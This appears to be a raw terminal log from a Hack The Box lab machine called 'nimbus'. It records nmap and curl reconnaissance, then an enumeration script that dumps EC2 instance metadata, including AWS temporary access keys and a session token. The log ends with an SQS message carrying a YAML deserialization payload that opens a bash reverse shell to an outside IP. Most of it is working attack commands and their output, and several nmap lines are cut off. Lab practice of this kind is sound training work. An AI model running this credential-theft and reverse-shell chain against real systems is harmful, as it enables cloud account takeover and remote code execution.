ajp㉿kali)-[~/codeplay/htb/machines/nimbus]
└─$ sudo nmap -sC -sC --reason -o4 ./nmap/nimbus 10.129.24
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-30 13:
Unable to split netmask from target expression: "./nmap/ni
Stats: 0:02:55 elapsed; 0 hosts completed (1 up), 1 underg
SYN Stealth Scan Timing: About 51.71% done; ETC: 13:26 (0:
Stats: 0:08:22 elapsed; 0 hosts completed (1 up), 1 underg
SYN Stealth Scan Timing: About 83.17% done; ETC: 13:29 (0:
Nmap scan report for 10.129.245.218
Host is up, received echo-reply ttl 63 (0.39s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 63
| ssh-hostkey: 
|   256 eb:ab:8f:be:99:02:0b:3e:c4:1c:83:b2:66:2f:17:13 (E
|_  256 c1:69:ab:84:f3:88:8b:b3:8a:ae:e2:28:35:54:35:0b (E
80/tcp open  http    syn-ack ttl 63
|_http-title: Did not follow redirect to http://nimbus.htb

Nmap done: 1 IP address (1 host up) scanned in 634.79 seco

Looking at the header information

curl -I nimbus.htb
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Wed, 02 Dec 2026 16:18:37 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1922
Connection: keep-alive

python3 enumerator_script.py 
/latest/meta-data/ami-id: ami-0c55b159cbfafe1f0
/latest/meta-data/hostname: ip-10-0-1-42.ec2.internal
/latest/meta-data/instance-id: i-0a1b2c3d4e5f6789a
/latest/meta-data/instance-type: t3.medium
/latest/meta-data/local-hostname: ip-10-0-1-42.ec2.internal
/latest/meta-data/local-ipv4: 10.0.1.42
/latest/meta-data/iam/info: {
  "Code": "Success",
  "LastUpdated": "2025-01-15T12:34:56Z",
  "InstanceProfileArn": "arn:aws:iam::847219365028:instance-profile/nimbus-web-profile",
  "InstanceProfileId": "AIPAQX4PG7L2K9M3N5R8K"
}
/latest/meta-data/placement/availability-zone: us-east-1a
/latest/meta-data/placement/region: us-east-1
/latest/meta-data/iam/security-credentials/nimbus-web-role: {
  "Code": "Success",
  "LastUpdated": "2026-12-03T18:24:46Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAQX4PG7L2K9M3N5R8",
  "SecretAccessKey": "bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs",
  "Token": "IQoJb3JpZ2luX2VjEHQaCXVzLWVhc3QtMSJGMEQCIBhV9zPmK3wQjL4nT8vR2xY7AoFqUk5HsP6BeMcW1aDgAiAR4tNoXzKp8VnJqL7mC3xY9FhWdQ5GBPmRkX2vT8jY6yqsAQiK//////////8BEAEaDDAwMDAwMDAwMDAwMCIMNZ5tQ7vEX2pKlHfqKtoBQwK5HmBcN4gXjVrUe1Pk9YsZ7DqWfThN3bMRoLYyJsKn8GpVxAcQ5VeWk2HiqXbF6CnXmM4PdYpL3rJzKqGtNvBfHcWyXa8jPzTn5LRMkV1QbWdAyKpGfHzNvU8TmEcL2qPdRhJsKgGn3VyXmFbBcNJ7QrHe5VpDxKfM",
  "Expiration": "2026-12-04T00:24:46Z"
}

$ aws --profile nimbus sts get-caller-identity
{
    "UserId": "AROAQX4PG7L2K9M3N5R8H:i-0a1b2c3d4e5f6789a",
    "Account": "847219365028",
    "Arn": "arn:aws:sts::847219365028:assumed-role/nimbus-web-role/i-0a1b2c3d4e5f6789a"
}

aws --profile nimbus sqs send-message --queue-url http://floci:4566/847219365028/nimbus-jobs --message-body '!!python/object/apply:os.system ["bash -c \"bash -i >& /dev/tcp/10.10.15.169/443 0>&1\""]" 
quote> "
quote> '
{
    "MD5OfMessageBody": "21821cf6ec910b89492887eadf8c880d",
    "MessageId": "e472dd8a-271a-483b-aaf3-7fa5323664ec"
}
    